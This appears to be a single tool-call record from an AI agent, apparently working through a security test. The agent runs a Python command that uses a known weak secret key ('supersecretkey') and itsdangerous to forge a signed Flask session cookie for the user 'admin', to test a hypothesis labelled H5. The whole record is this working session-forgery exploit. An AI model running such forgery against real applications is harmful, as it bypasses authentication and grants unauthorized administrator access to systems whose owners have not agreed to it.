# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用已知secret_key伪造admin session cookie验证H5

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, generate Flask session cookie with secret_key=supersecretkey and username=admin","directly_call_identifier":"forge_admin_session","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nfrom itsdangerous import URLSafeTimedSerializer\nimport json\n\n# Flask's default serializer uses salt='cookie-session'\ns = URLSafeTimedSerializer('supersecretkey', salt='cookie-session')\npayload = {'username': 'admin'}\nsigned = s.dumps(payload)\nprint(signed)\n\"","timeout":10},"human_readable_thought":"用已知secret_key伪造admin session cookie验证H5"}
```

